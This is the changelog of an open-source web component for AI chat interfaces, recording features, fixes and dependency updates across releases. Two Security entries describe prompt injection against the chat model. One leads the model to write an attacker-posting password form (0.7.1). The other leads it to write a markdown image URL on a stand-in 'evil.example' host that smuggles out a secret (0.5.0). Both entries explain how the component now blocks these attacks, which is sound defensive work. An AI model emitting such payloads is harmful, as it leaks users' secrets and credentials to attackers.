# Changelog

All notable changes to `ai-chat-element` are documented here. This project
adheres to [Semantic Versioning](https://semver.org/) and the format is based on
[Keep a Changelog](https://keepachangelog.com/).

## [Unreleased]

### Documentation

- **`AI_USAGE.md` corrected and completed.** Its plain HTML example only worked
  with a bundler, and two examples put an API key in the browser. It now also
  covers server rendering (Next.js, Nuxt, SvelteKit), giving the chat a height, a
  complete server route, Vue, Angular and Svelte, and every slot in one list.
- New page, [Use with AI](https://ai-chat-element.dev/guide/use-with-ai). Every
  docs page is also available as Markdown: add `.md` to its address.

## [0.7.3] - 2026-12-19

Working examples and current dependencies. Nothing in the API changed.

### Changed

- Bundled DOMPurify 3.5.0 → 3.5.1 and marked 18.3.0 → 18.4.1.
- The documentation has its own site: https://ai-chat-element.dev

### Documentation

- **Copy-paste examples fixed.** The custom-backend samples broke letters split
  between two network chunks (Arabic, accents, emoji) and showed a failed
  request's error page as the answer. The server sample is now a complete,
  working route. If you copied one, use
  `decoder.decode(value, { stream: true })` and check `res.ok`.
- Examples use `gpt-6-luna`: OpenAI shuts down `gpt-4o-mini` on 14 January 2027.
- Next.js: the sample now loads a named export with server rendering off.

## [0.7.2] - 2026-12-19

### Fixed

- **Code was hard to read when the OS was in light mode.** Code blocks are dark
  in every theme, but the syntax colours switched to GitHub's light palette
  under a light OS: dark-blue strings and dark-red keywords on a near-black
  block (about 1.3:1). It also ignored `theme="dark"`. The colours now always
  match the dark code block. Present since 0.1.0.

### Changed

- **Less empty space under a finished reply.** The gap between messages
  (`--ai-chat-gap`) was also added after the LAST message, on top of the list's
  bottom padding, leaving about 85px between a reply and the input box. The gap
  now applies only between messages, and `--ai-chat-messages-padding` defaults
  to `20px 16px 12px` (was `20px 16px`). Set it back to `20px 16px` for the old
  bottom padding.

## [0.7.1] - 2026-12-07

A security patch. Upgrading is recommended for everyone; nothing in the API
changed.

### Security

- **A reply can no longer render a form.** Text planted in what a model reads
  (a web page, a document, a tool result) could talk it into writing a
  `<form action="https://attacker…">` with a password box and a button. It
  rendered inside the chat, looking like part of the app, and whatever the
  reader typed was posted to the attacker. Replies now drop `form`,
  `textarea`, `select`, `option`, `optgroup`, `datalist`, `fieldset` and
  `legend` (other inputs were already removed) and keep their text. Markdown
  task-list checkboxes still render.
- **Bundled DOMPurify 3.4.18 → 3.5.0**, which fixes
  [GHSA-hrxw-jjj6-2g2j](https://github.com/advisories/GHSA-hrxw-jjj6-2g2j)
  (high). The component never enables `SAFE_FOR_TEMPLATES`, the option that
  advisory needs, so it wasn't exploitable here, but the vulnerable copy was
  inside `dist/` and scanners flag it. The minimum is now `^3.5.0`. Bundled
  `marked` 18.2.1 → 18.3.0.
- `SECURITY.md` lists form controls among what a message can never contain,
  and GitHub's private vulnerability reporting (the link it already gave) is
  now switched on for the repository.

## [0.7.0] - 2026-11-20

Reasoning and tool calls (issue #8), a dependency and security update, and four
scroll fixes found by testing long replies in a real browser.

### Added

- **Reasoning ("thinking").** A one-line **"Thinking… 4s"** while the model
  thinks, then **"Thought for 12s"** — collapsed by default; the reader opens it
  to read the reasoning in a quieter, capped column. It sits where it happened
  (reasoning mid-answer gets its own toggle between the paragraphs), the
  reader's open/close survives streaming, and reasoning the provider hides still
  shows its duration. New attribute **`reasoning="collapsed|expanded|hidden"`**,
  vars `--ai-chat-reasoning-color/-font-size/-border-color/-max-height`, parts
  `reasoning`, `reasoning-trigger`, `reasoning-content`, labels `thinking`,
  `thoughtFor` (`{duration}`), `thoughtProcess`.
- **Tool calls.** One row per call: status icon, name (or `title`), state
  (*Preparing… / Running… / Done / Failed*), live duration. It opens to the
  call's **Input** and **Result** as highlighted JSON with a copy button;
  arguments show while they stream in; a value too long to show whole (over
  20,000 characters) shows its start and Copy takes all of it (new label
  `moreCharacters`); a failed call shows its error without
  being opened; a call cut off mid-run reads *Didn't finish* and one that never
  started *Not run* (never a spinner forever, even after a reload). New
  attribute **`tools="collapsed|expanded|hidden"`**, property
  **`renderTool(tool, message) => Node | null`** to draw a result yourself (a
  chart, a map) — called once per change of that call, not per token. Vars
  `--ai-chat-tool-bg/-border-color/-radius/-font-size/-running-color/-success-color/-error-color/-output-max-height`,
  parts `tool`, `tool-header`, `tool-status`, `tool-name`, `tool-body`,
  `tool-input`, `tool-output`, `tool-error`, labels `toolPending`,
  `toolRunning`, `toolSuccess`, `toolError`, `toolIncomplete`, `toolNotRun`,
  `toolInput`, `toolOutput`.
- **`message.steps`** (`ReasoningStep | ToolStep`, in order, each with `at` —
  where in the answer it happened). `content` stays the whole answer text, so
  copy, edit, retry and what's sent to the model are unchanged. Persist `steps`
  to show them again on reload. New exported types `MessageStep`,
  `ReasoningStep`, `ToolStep`, `ToolState`.
- **Two new stream chunks**: `{ type: 'reasoning', delta, redacted? }` and
  `{ type: 'tool', id, … }` (create or update the call with that id; an
  `output` implies success, an `error` failure). **`functionAdapter`** now
  accepts `string | StreamChunk` yields, so a backend agent loop streams steps.
- **The built-in adapters show steps on their own.** `anthropicAdapter`:
  thinking (including redacted and omitted), `tool_use` with streamed input,
  and server tools (web search, code execution) and MCP calls with their
  results. `openAIAdapter`: `reasoning_content` / `reasoning`, `tool_calls`
  fragments, and a reply that starts with `<think>…</think>` (new option
  **`thinkTags`**, default `true`). Plain text streams are unchanged.

### Changed

- **`ai-chat:message` fires for a turn of only tool calls** (it used to need
  text), and such a turn is announced to screen readers by what it did
  ("deploy: Done, notify: Failed") instead of "No response."
- **Dependencies updated; `npm audit` 11 → 0.** The bundled runtime libraries
  are the latest (dompurify 3.4.18 — 0.6.0 shipped a version with a moderate
  advisory; marked 18, lit 3.3.3, highlight.js 11.12). Built with Vite 8, and
  still one self-contained file per entry: `dist/ai-chat-element.js` is 99.7
  KB gzipped with all of the above (0.6.0: 99.8 KB), `dist/adapters/index.js`
  4.0 KB.

### Fixed

- **A scroll-up during a stream was undone.** Every token queues a scroll to
  the bottom for the next frame; scrolling up between the two snapped you back
  15ms later. The queued scroll now stands down for the reader (wheel, touch,
  PageUp/↑/Home).
- **Jump-to-latest could miss.** It aimed at where the bottom was when clicked;
  a fast reply moved it, so it landed short and never followed again. It now
  follows from the click.
- **Switching chats while scrolled up opened the new one mid-history**, at the
  old chat's scroll offset. A different conversation now opens at its latest
  message (older messages loaded above don't count as a switch).
- **A long chat could ask for older messages just by opening** (with
  `has-earlier`), before the reader scrolled anywhere.
- **Screen readers no longer hear every streamed token.** The message list is
  `role="log"`, which is a polite live region *by default*; 0.1.5 meant to stop
  the per-token announcements by leaving `aria-live` off it, which kept it
  live. It now says `aria-live="off"` (Chrome's accessibility tree showed
  `live="polite"` before, none after). The settled reply is still announced
  once.
- **`openAIAdapter` with `n > 1`** mixed other choices into the answer when a
  server sent each choice in its own chunk (it always read `choices[0]`). Only
  choice 0 is the answer now.
- **Saved steps are never trusted.** A conversation restored from an app's
  storage with broken steps (not a list, junk entries, garbage positions or
  times, unknown step types) renders what it can and skips the rest — before,
  some of these crashed the whole chat or dropped the answer text. Backends
  sending the wrong types (a number as reasoning, an Error object as a tool
  error) are handled the same way.
- **Right-to-left.** The reasoning column and tool rows mirror in an RTL page
  (the duration at the far end, the error under the name, the rule on the
  right) — they used physical left/right CSS.
- **Keyboard focus ring** on the new controls uses the component's own ring
  (a test now sweeps every focusable control, so a new one can't miss it).

## [0.6.0] - 2026-10-08

Files in a reply, a visible copy, and two fixes found in the admin dashboard.

### Added

- **Files in a reply, as cards.** A `kind: 'file'` attachment on an assistant
  message renders as a card BELOW the text — icon, name, and a new optional
  **`detail`** line ("CSV · 23 rows") — the way ChatGPT and Claude hand you a
  file. With a URL it is a download link; without one it is a button and the new
  cancelable **`ai-chat:attachment-click`** `{ attachment, message, index }` is
  where you make the file. **`busy: true`** shows the new `preparingFile` label
  and disables it. New parts `file-card`, `file-card-name`, `file-card-detail`;
  new label `openFile`. Files on a sent message are cards too, still above the
  text. Only `https:`, `http:`, `blob:` and `data:` URLs become links.

### Changed

- **Copying a message shows a tick.** The copy button swaps its icon for a tick
  for 1.5s and its name to the `copied` label ("Copied!"), so the copy is
  visible and announced; before, it only flashed the accent colour. Swap the
  tick with the new **`copied-icon`** slot.

### Fixed

- **The drawer takes focus however it opens.** Opening it with your own button
  (`aside-open`, e.g. with `hide-aside-toggle`) now moves keyboard focus into it,
  like the built-in toggle, and closing hands focus back to whatever had it.
- **Scrolling to the top always loads earlier messages.** A conversation that
  overflowed the view by less than the 200px look-ahead never asked for more
  (`load-earlier="scroll"`): its top was already in range while the chat opened
  at the bottom, so reaching it reported nothing new.

## [0.5.0] - 2026-10-08

Long conversations, safer replies, and the fixes found by using the component
in a real admin dashboard (Angular). **Two behaviour changes** to check when
upgrading: images in replies no longer render unless you add `allow-images`, and
on a narrow chat the sidebar is now a drawer instead of disappearing.

### Added

- **The sidebar on a narrow chat is a drawer.** Below **`aside-breakpoint`**
  (560px by default) of the chat's OWN width — a phone, or a narrow panel on a
  desktop — the sidebar slides over the conversation, opened by a built-in
  toggle (in the header, or floating). Backdrop, Esc or a `conversation-id`
  change closes it; focus moves in and back out; no slide on first render.
  Drive it with **`aside-open`** (reflected) and **`hide-aside-toggle`**, follow
  it with **`ai-chat:aside-toggle`** `{ open }`. New: `--ai-chat-aside-drawer-bg`,
  `--ai-chat-aside-scrim`, parts `aside-toggle` / `aside-scrim`, slot
  `aside-toggle-icon`, labels `openAside` / `closeAside`.
  - **Behaviour change:** below 560px of SCREEN the sidebar used to vanish with
    no way to reach it. `aside-breakpoint="0"` keeps it inline at every width.
  - The header title now takes the free space, so it sits beside a leading
    toggle; a trailing New-chat button still ends the row.

- **Your own buttons in a message's actions row.** Set `messageActions` to a
  function `(message) => MessageAction[]` (`{ id, label, icon?, disabled? }`)
  and pressing one fires **`ai-chat:message-action`** `{ actionId, message,
  index }` — e.g. "Download as Excel" only on answers that hold a table. A
  callback, not a slot: a slotted node can't appear under every message, and
  clones lose their listeners. Icons are SVG markup, sanitized; a callback that
  throws shows no actions instead of breaking the chat. New part
  `custom-action`; new exported type `MessageAction`.

- **Reply content you can theme: tables, links, headings, lists.** Twelve new
  variables, every default derived from the palette (so dark mode follows and
  every app looks better without setting anything): `--ai-chat-table-header-bg`
  / `-header-fg`, `--ai-chat-table-row-divider`, `--ai-chat-table-stripe-bg`,
  `--ai-chat-table-cell-padding`, `--ai-chat-table-radius`,
  `--ai-chat-link-color` / `-link-hover-color`, `--ai-chat-strong-fg`,
  `--ai-chat-heading-fg`, `--ai-chat-marker-color`, `--ai-chat-blockquote-border`.
  - **Behaviour change (visual):** tables now have a tinted header row, rules
    between rows only (no vertical lines) inside a rounded frame, and tabular
    numerals; markdown column alignment (`|--:|`) is honoured. Headings are
    sized for a chat reply; `hr` is a thin rule. In dark mode links are lifted
    off the accent so they stay readable (indigo on near-black was ~3:1).

- **Dash-named events for framework templates.** Every `ai-chat:*` event also
  fires as `ai-chat-*` (`ai-chat-message`, `ai-chat-new-chat`, …) with the same
  detail; cancelling either cancels both. The README's Angular example was
  wrong: Angular reads `(ai-chat:message)` as a global target and fails to
  compile — it now binds `(ai-chat-message)`.

- **`assistant-avatar-src` / `user-avatar-src`** — set an avatar from an image
  URL, no slot needed. Slotted avatars are cloned into each message inside the
  shadow DOM, so a framework component styled by page CSS rendered blank there;
  the README now says so plainly.

- **`--ai-chat-avatar-bg`** — the avatar tile on its own (it used to always
  take the assistant bubble colour, so a transparent picture sat on a grey
  square). Defaults to `--ai-chat-assistant-bg`, so nothing changes unless set.
- **`--ai-chat-messages-scrollbar-gutter`** (default `stable`) and
  **`--ai-chat-aside-scrollbar-gutter`** (default `auto`) — whether each
  scroller reserves its scrollbar's width.
  - **Behaviour change:** the history list no longer reserves an empty strip on
    its edge when it doesn't scroll. Set it to `stable` for the old look.

- **Long conversations: load earlier messages.** Show the newest page of a
  conversation and load older ones as the reader scrolls up. Set
  **`has-earlier`**; the component shows a "Load earlier messages" control at
  the top and fires **`ai-chat:load-earlier`** `{ conversationId, oldest }` when
  the reader nears the top or presses it; you answer with
  **`prependMessages(older)`**, which adds them above while keeping exactly what
  the reader was looking at in place. Fires once per load (no duplicate requests
  on a fast scroll), keeps loading while a short history doesn't fill the view,
  and drops a load that was out for a conversation no longer on screen.
  **`load-earlier="button"`** loads only on a click. New parts `load-earlier` /
  `load-earlier-row`, labels `loadEarlier` / `loadingEarlier`. The component
  still never fetches — you own storage and paging.

### Security

- **Replies can no longer load URLs by themselves (markdown image
  exfiltration).** DOMPurify's defaults let a reply contain `<img>`, so a model
  talked into writing `![](https://evil.example/?d=<secret>)` made the reader's
  browser send the secret out the moment the reply rendered — and `style`
  attributes/tags (`background:url()`, `@import`), `srcset`, media posters, SVG
  images and image inputs could do the same. All of these are now removed;
  an image renders as its alt text. Links always get `rel="noopener noreferrer"`.
  - **Behaviour change:** images in replies no longer show by default. To keep
    them, add **`allow-images`**, ideally with **`image-hosts`** — an allowlist
    of URL prefixes (`https:` only, loaded with no referrer).
  - Markdown task-list checkboxes still render.

### Fixed

- **Sending with no `.transport` now says so in the console.** It used to fire
  only `ai-chat:error`, so an app that didn't listen saw the send button do
  nothing at all. A `console.warn` explains it, once per element.

- **`attr="false"` now turns a boolean attribute off, as the docs always said.**
  Lit's stock converter treated any present attribute as true, so
  `show-timestamps="false"` — the natural way to write it in an Angular or Vue
  template — switched timestamps **on**. Applies to all 15 boolean attributes;
  presence, `""` and `"true"` still mean on, and reflection is unchanged.

- **Playground: sidebar clicks needed 3-4 presses while a reply streamed in the
  background.** The history list was rebuilt on every
  `ai-chat:background-message` token, which replaced the row under the cursor
  between mousedown and mouseup so the click never fired. Per-token updates now
  only sync the generating-dot in place (`syncDots()`); the list is rebuilt
  only when a reply settles. If your own history sidebar does the same, don't
  rebuild list DOM from a per-token event.

## [0.4.0] - 2026-08-20

### Added

- **Background streaming on conversation switch.** Switching conversations (or
  hitting New-chat) while the AI is still replying no longer throws the reply
  away — the request keeps running, and **switching back shows it still
  streaming live**, tokens arriving in the chat as if you'd never left. This is
  the ChatGPT/Claude behaviour.
  - New attribute **`conversation-id`** — your own storage key for the
    conversation on screen. Set it whenever you swap `.messages` and everything
    else is automatic: the component recognizes a conversation with a reply in
    flight, re-attaches the live message, and re-arms the Stop button so the
    user can interrupt it now that it's visible.
  - New event **`ai-chat:background-message`**
    `{ conversationId, message, done }`, for **persisting** a reply that settles
    while the user is looking elsewhere. Fires per token with `done: false` and
    once with `done: true` when it settles (including on failure, with
    `message.error` set). `conversationId` is the id captured when the turn was
    *sent*, so it's always the right storage key.
  - New method **`isGenerating(conversationId)`** → `boolean`, for marking a row
    in your own history list (the playground shows a small pulsing dot).
  - `stop()` (and the Stop button / Esc) still aborts unconditionally: pressing
    Stop means you don't want the reply at all, which is different from
    navigating away. Removing the element also aborts every detached stream, so
    a background reply never outlives the component.
  - The component still owns exactly **one visible conversation** — you still own
    history and storage. It holds a background reply only until it settles.

### Changed

- **`clear()` no longer cancels an in-flight reply** — it detaches it (see
  above) instead of calling `stop()`. This is a behavior change: previously a
  New-chat mid-stream silently discarded a reply you'd already paid for, with no
  way for the consumer to recover it.
  - New attribute **`abort-on-switch`** restores the old behavior, cancelling
    the request the moment the conversation is switched or cleared.
- **`clear()` also clears `conversation-id`** when it detaches a running reply,
  so the fresh chat doesn't adopt the outgoing conversation's stream. Assign
  your own id on `ai-chat:new-chat`.

### Fixed

- **Smooth streaming for long replies.** Every streamed token used to re-parse
  the ENTIRE message (marked + DOMPurify + highlight.js) and rebuild its whole
  DOM subtree, so per-token cost grew with the reply — measured ~29ms p95 /
  ~79ms worst-case at 58KB, i.e. multiple dropped frames per token, felt as
  choppy scrolling while streaming. Markdown for a streaming message is now
  rendered incrementally: completed blocks (per marked's own lexer — tables,
  lists, and fences are never split) are frozen once, each in its own DOM node,
  and only the small live tail is re-rendered per token. Cost is now flat
  regardless of reply length (~4ms p95 at 58KB; ratio-tested so a regression
  fails CI). The incremental output is verified DOM-equivalent to a full parse,
  and settled messages still take the plain single-parse path.
- **The playground is usable on a phone.** The controls panel used to stack on
  top of the chat, squeezing it into a few unreachable pixels with no way to
  scroll to it. Below 900px it's now an off-canvas drawer (hamburger in the top
  bar, tap-the-scrim or Esc to close) and the chat gets the full viewport. The
  top bar no longer wraps to three lines at phone width either.

## [0.3.0] - 2026-08-11

### Added

- **Per-message actions (copy & edit).** Hovering a message reveals an actions
  row beneath it, keyboard-reachable and hidden until needed.
  - **Copy** is built in and **on by default** on both roles (`show-copy`). It
    copies the message's text and flashes the accent color to confirm.
  - **Edit** is opt-in (`show-edit`) and appears on **user messages only** — the
    bubble itself becomes editable (Enter saves, Shift+Enter newlines, Esc
    cancels) rather than opening a separate input. On confirm the component
    fires cancelable **`ai-chat:message-edit`** `{ index, message, newContent }`
    and **does not mutate `.messages`**: the consumer owns what an edit means.
    The conventional ChatGPT behaviour is
    `chat.messages = chat.messages.slice(0, index); chat.send(newContent)`, which
    is what the playground demonstrates.
  - New parts: `message-actions`, `action-button`, `copy-button`, `edit-button`,
    `message-edit`, `edit-input`, `edit-actions`, `edit-save-button`,
    `edit-cancel-button`. New slots: `copy-icon`, `edit-icon`. New labels:
    `copyMessage`, `edit`, `saveEdit`, `cancelEdit`. New vars:
    `--ai-chat-action-radius` / `-size` / `-color` / `-hover-color` / `-hover-bg`.
- **Click an image to preview it full size** — works on both a staged
  composer thumbnail and an image already sent. Closes on the ✕, a backdrop
  click, or Esc. Fires cancelable **`ai-chat:preview`** `{ attachment }` first,
  so a consumer can suppress the built-in overlay and open their own lightbox.
  New parts `preview`, `preview-image`, `preview-close`; new labels
  `previewImage` / `closePreview`; new var `--ai-chat-preview-backdrop`
  (a subtle scrim by default; `0` removes it).
- **A hairline edge on images** so a light screenshot still reads as an object on
  a light chat, via `--ai-chat-image-border-width` (1px, `0` removes) and
  `--ai-chat-image-border-color`.

### Changed

- **Sent images now render outside the bubble** (the iMessage/ChatGPT treatment):
  the image floats on its own rounded corners above the turn, any accompanying
  text gets its own bubble below it, and an image-only turn renders **no bubble
  at all** instead of an empty colored rectangle behind the picture.

### Fixed

- **A screenshot-sized image sat on the left of a user turn instead of hugging
  the right.** A real pasted screenshot has a huge natural width, which stretches
  every `fit-content` wrapper to the full column while only the `<img>` itself is
  width-capped — so the image needed the auto margin, not its wrappers. Tiny test
  fixtures never reproduced it; the regression test now uses a 1600×900 image.

- **File & image attachments** (opt-in via `allow-attachments`). Adds a built-in
  attach button to the composer plus **drag-drop** and **paste** (paste a
  screenshot straight into the input) — all three funnel through one pipeline.
  - **Images auto-send** to the built-in OpenAI / Anthropic adapters as the
    provider's native image format (OpenAI `image_url`, Anthropic base64/url
    image blocks). Non-image files render in the UI and reach the consumer via
    `ai-chat:submit` (with the raw `File`), so a consumer's own backend can handle
    them — but they are **not** auto-sent (the streaming chat APIs have no slot for
    a generic file). A message with no image attachments serializes to a plain
    `content` string exactly as before — zero change for existing consumers.
  - **`hide-attach-button`** keeps paste + drag but hides the built-in button, for
    consumers who want paste-a-screenshot without a visible button (or who supply
    their own trigger via `composer-actions-start` + the new `openFilePicker()`
    method).
  - New model: `ChatMessage.attachments?: Attachment[]` and an exported
    `Attachment` type. New attributes: `allow-attachments`, `hide-attach-button`,
    `accept` (default `image/*`), `max-attachments` (default 5),
    `max-attachment-size` (bytes; 0 = no cap). New events: cancelable
    **`ai-chat:attach`** (mutate `attachment.url`
    to swap in an uploaded URL before send; `preventDefault()` to handle files
    yourself) and **`ai-chat:attach-rejected`** (`type` / `size` / `too-many`).
    `ai-chat:submit` now also carries `attachments`. `send(text, attachments?)`.
  - New parts (`composer-attachments`, `attachment-chip`, `attachment-remove`,
    `message-attachments`, `message-attachment`, `attach-button`), `attach-icon`
    slot, 3 CSS vars (`--ai-chat-attachment-radius`, `-thumb-size`,
    `-image-max-width`), and 5 labels (`attach`, `removeAttachment`,
    `attachTooLarge`, `attachWrongType`, `attachTooMany`). Playground gained an
    Attachments panel + event-log wiring. 77 → 95 tests.
- **Continuous integration.** A standalone `ci.yml` workflow runs typecheck, the
  full test suite (in real Chromium), and the library build on every push and PR
  to `main`; `main` is branch-protected with CI as a required check. Previously
  the suite only ran as a side effect of the Pages deploy.
- **`CONTRIBUTING.md` and `SECURITY.md`.** Contributor setup / conventions and a
  private vulnerability-reporting policy (with the markdown-render sanitization
  scope spelled out).
- **README badges** — npm version, gzipped bundle size, CI status, and license.

### Changed

- **Name/timestamp meta now aligns to the message text, not the bubble edge.**
  The horizontal inset of the meta row tracks the bubble's text inset (new
  `--ai-chat-bubble-inset-x`, default 14px, from which `--ai-chat-bubble-padding`
  derives its horizontal value) — so the label sits directly above the first line
  of text for both the user bubble and the assistant bubble.
- The Plain-HTML example now **pins the `esm.sh` CDN URL** to a specific version
  (`ai-chat-element@0.2.0`) so a future release can't change a consumer's page
  unannounced, with a note on how to opt back into `latest`.

### Fixed

- **Jump-to-latest button no longer sticks after New chat.** Clearing the
  conversation while scrolled up left the scroll-to-bottom arrow visible (and
  inert — the empty chat had nothing to scroll); `clear()` now resets the
  scroll-follow state so a fresh chat starts pinned with no jump button.
- Corrected 3 broken `#custom-backend` anchor links in the README (an emoji in
  the heading had poisoned the generated slug).

## [0.2.0] - 2026-07-17

Feature release: stop-reason + token-usage metadata, a streaming auto-follow
fix, and a docs pass (React/SSR, parts, imperative API).

### Added

- **Finish reason & token usage on completed turns.** A settled assistant
  message now carries two new optional fields — `finishReason` and `usage` —
  which flow out on `ai-chat:message`, letting consumers detect a reply truncated
  at the token limit, a safety refusal, or show token cost. Both are normalized
  across providers:
  - `finishReason: FinishReason` — one vocabulary regardless of backend:
    `'stop'` | `'length'` (truncated) | `'content_filter'` | `'tool_calls'` |
    `'other'`. The provider's raw string is preserved on the transport's `done`
    chunk as `rawFinishReason`.
  - `usage: TokenUsage` — `{ inputTokens?, outputTokens? }`, populated when the
    provider reports them.

  The OpenAI adapter now sends `stream_options: { include_usage: true }` so the
  provider emits a trailing usage chunk (consumers pass nothing); the Anthropic
  adapter reads `message_start` (input tokens) and `message_delta` (stop reason +
  output tokens). Providers/servers that don't report this metadata (e.g. some
  Ollama builds) simply leave the fields `undefined`. New exported types
  `FinishReason` and `TokenUsage`; the `StreamChunk` `done` variant gained
  optional `finishReason` / `rawFinishReason` / `usage`. Additive — existing
  transports and consumers are unaffected. Verified with red-on-old-code tests
  for both adapters and the component (77 tests total this release, up from 67).

### Fixed

- **Auto-follow no longer stops when streamed markdown restyles.** Mid-stream,
  each token re-renders the message's markdown, and the rendered content can
  suddenly shrink (prose collapsing into a code block/table). Pinned at the
  bottom, that shrink made the browser clamp `scrollTop` down and fire a scroll
  event indistinguishable from the user scrolling up — so the view stopped
  following the reply exactly when markdown styling kicked in. The scroll
  handler now unpins only on a *genuine* upward scroll (one that ends away from
  the bottom with unchanged content); reflow clamps are ignored. A real user
  scroll still unpins instantly. Regression-tested in a sized real viewport
  (red-on-old-code verified).

### Documentation

- **React / Next.js docs corrected and expanded.** The JSX shim now augments
  `React.JSX.IntrinsicElements` (typed, not `any`); documented that custom events
  (`ai-chat:message` etc.) use `addEventListener`, not `onXxx` props; and added an
  **SSR warning** — importing the package calls `customElements.define`, which
  crashes on the server, so Next.js needs `'use client'` + `dynamic(…, { ssr:false })`.
  Fleshed out the Vue (`isCustomElement`) and Angular (`CUSTOM_ELEMENTS_SCHEMA`
  placement) notes.
- **Documented the per-role message parts** `message-user` / `message-assistant` /
  `message-system` (already rendered, previously undocumented), so one side can be
  styled without a `[data-role]` selector.
- **Documented imperative-API return types and event payloads** — `send()` /
  `retry()` return `Promise<boolean>`, `addMessage()` returns the created
  `ChatMessage` without sending, and `ai-chat:new-chat` is cancelable — as tables
  in both docs.

## [0.1.5] - 2026-07-16

Bug-fix + accessibility release. No breaking changes; all additive or corrective.

### Added

- **Keyboard focus ring.** Every interactive control (send/stop, retry, new-chat,
  clear, jump, code-copy, composer) now shows a visible ring on keyboard focus
  (`:focus-visible` only — never on a mouse click), fixing an invisible-focus
  WCAG 2.4.7 gap. It's deliberately subtle by default (a thin, softened-accent
  ring) and fully customizable via three new CSS variables:
  `--ai-chat-focus-color`, `--ai-chat-focus-width` (`0` removes it), and
  `--ai-chat-focus-offset`. Documented in both docs; brings the total to 54 vars.

### Changed

- `--ai-chat-bubble-padding` default `4px 14px` → `6px 14px` (a little more
  breathing room in bubbles).

### Fixed

- **SSE parser dropped the last event when a stream closed without a trailing
  blank line.** The read loop only emitted an event once it saw the separating
  blank line, so a server/proxy that closed right after the final event — the
  common case for Ollama's OpenAI-compat shim and its `data: [DONE]` line — lost
  the last token(s) or the `[DONE]` sentinel, cutting responses short. The parser
  now flushes any trailing buffer as a final event at stream end.
- **Multi-byte characters split across the last two network chunks were lost.**
  The `TextDecoder` was never flushed, so trailing bytes of an emoji/CJK/accented
  character buffered at the split point vanished when the stream ended. Now flushed.
- **Multiple `data:` lines in one SSE event are concatenated with `\n`** per the
  spec, instead of being parsed as separate (and, for split JSON, invalid) lines.
  No effect on OpenAI/Anthropic (single-line data today); hardens "any compatible
  server".
- **Failed requests now surface the provider's actual error message** instead of
  a raw JSON envelope truncated mid-token. A 401 that used to read
  `Request failed: 401 Unauthorized – {"error":{"message":"Incorrect API ke`
  now reads `Request failed (401 Unauthorized): Incorrect API key provided.`
  The error parser (new shared `adapters/errors.ts`) understands the
  `{ error: { message } }`, flattened `{ error }`, and top-level `{ message }`
  shapes, and falls back to a cleanly ellipsised body for anything else.
- **The jump-to-latest scroll now honors `prefers-reduced-motion`.** It used
  `scrollTo({behavior:'smooth'})`, which ignores the CSS `scroll-behavior: auto`
  reduced-motion override, so users who asked for reduced motion still got an
  animated scroll (WCAG 2.3.3). The behavior is now gated on the media query in JS.
- **Keyboard focus is no longer dropped when a focused control disappears.**
  Retry (removes the failed message), Stop (swaps Stop→Send), New-chat/clear
  (empties the view), and a click on Send (swaps Send→Stop) all destroyed the
  element under focus, leaving focus on `<body>`. Focus now returns to the
  composer input in each case — but only when focus was already inside the
  widget, so a programmatic `clear()` from elsewhere on the page never yanks
  focus in.
- **Streaming no longer spams the screen reader.** The message list was a
  `role="log"` with `aria-live="polite"`, so every streamed token re-announced
  the growing partial reply token-by-token — an unusable firehose. The log is no
  longer a live region; instead a single visually-hidden `role="status"` region
  announces the settled reply (or the error / empty-response note) ONCE per turn,
  after streaming completes.

## [0.1.3] - 2026-07-15

**Critical fix. Every earlier version (0.1.0, 0.1.1, 0.1.2) is broken for any
consumer who bundles the package — please upgrade.**

### Fixed

- **The component was silently deleted from consumers' production builds.**
  `package.json` declared `"sideEffects": ["**/register.js", "**/register.ts"]`
  — files that have never existed in this project. That tells every bundler
  nothing else here has side effects, so it may drop what looks unused. But
  importing the entry point IS the side effect: it registers `<ai-chat>` via
  Lit's `@customElement` decorator, and no export is referenced. Rollup/webpack
  therefore tree-shook the entire component away: `import 'ai-chat-element'`
  (the first line of the README's quick start) produced an ~0.8 kB bundle with
  no element in it, `customElements.get('ai-chat')` returned undefined, and
  `<ai-chat>` rendered as an inert unknown tag.

  Dev servers don't tree-shake, so this worked in development and failed only in
  a production build — with no error or warning. Now `"sideEffects": true`,
  which is correct: importing this package's entry is a side effect by design.

### Added

- `npm run verify:bundling` — builds a throwaway consumer app against the real
  packaged `dist/`, resolved through `node_modules` as a bare specifier, and
  fails if the element registration doesn't survive production tree-shaking. It
  now gates `prepublishOnly`, alongside the typecheck, tests and build. No
  existing test could catch this class of bug: our own tests import symbols
  directly (nothing to shake) and never bundle the package as a consumer would.

## [0.1.2] - 2026-07-15

Bug-fix release. Found by building a real consumer app against the published
0.1.1 package. No behaviour was removed; the one new API is additive.

### Added

- `--ai-chat-new-chat-radius` (defaults to `--ai-chat-button-radius`) — the
  sidebar's full-width New-chat button now has its own radius knob. Setting
  `--ai-chat-button-radius: 50%` for circular icon buttons used to turn that
  button into a pill, with no way to opt out short of `::part(clear-button)`.

### Fixed

- **A slotted `header` landed in an unstyled wrapper.** The `header` slot's
  container had no CSS at all — no padding, no divider, no layout — because the
  bar's styling lived only on the built-in header the slot replaces. Consumers
  had to re-derive the padding/border by eye, and content could wrap. Slotted
  header content now keeps the bar's frame (padding + bottom divider, centered
  row). The `header-slot` `::part()` is now documented in both docs.
- **Avatars only rendered on the first message of each role.** A slotted node is
  a single live DOM node, so it can only be projected into one `<slot>` — but a
  `<slot name="assistant-avatar">` was rendered inside *every* message, leaving
  all but the first empty. The slots now live in one hidden container per role
  and each message renders a clone. The authoring API is unchanged
  (`<span slot="user-avatar">`). This affected every consumer using avatars with
  more than one message per role since 0.1.0; 0.1.1 fixed the *detection* of
  slotted avatars but not this underlying projection problem.
- Slotted avatar content could overflow its round frame and be clipped square by
  the container's `overflow: hidden`, rendering as a squircle instead of a circle.
- **`ChatLabels` was not exported** from the package entry point, so TypeScript
  consumers couldn't import it to type their `labels` / i18n object — even though
  it was documented as a public type. It is now exported alongside the other
  types (runtime behaviour is unchanged).

### Docs

- Documented the adapter options that were missing from the reference lists:
  `params` (both adapters), `headers`, and Anthropic's `browserAccess`.

## [0.1.1] - 2026-07-14

Bug-fix release. All fixes were found by end-to-end browser testing against the
published package; no public API was removed. Two additive API surfaces were
introduced (see **Added**).

### Added

- `emptyResponse` label and matching `empty-response` `::part()` — an empty
  assistant reply now renders a muted placeholder instead of a blank bubble.
- The empty state now shows a default chat-bubble icon (still replaceable via the
  `empty-icon` slot).

### Changed

- **`--ai-chat-outer-radius` now defaults to `var(--ai-chat-radius)`** (8px)
  instead of `0`, so the widget is rounded out of the box. Set it to `0` for the
  previous square frame — e.g. when your own container already rounds and clips
  the widget. (Note: a wrapper with `overflow: hidden` and square corners will
  clip the widget's rounding.)
